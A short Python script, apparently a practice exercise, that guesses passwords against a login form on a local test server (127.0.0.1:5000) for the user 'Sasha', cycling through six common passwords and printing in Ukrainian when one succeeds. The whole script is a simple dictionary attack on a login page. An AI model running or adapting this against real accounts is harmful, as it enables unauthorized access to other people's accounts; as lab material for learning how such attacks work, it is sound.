import requests

url = "http://127.0.0.1:5000/login"

username = "Sasha"

passwords = [
    "admin",
    "password",
    "123456",
    "qwerty",
    "123",
    "12345"
]
for password in passwords:
    data = {
        "username": username,
        "password": password
    }

    response = requests.post(
        url,
        data=data,
        allow_redirects=True
    )

    if response.url.endswith("/"):
        print("Пароль знайдено:", password)
        break

    print("Неправильний пароль:", password)
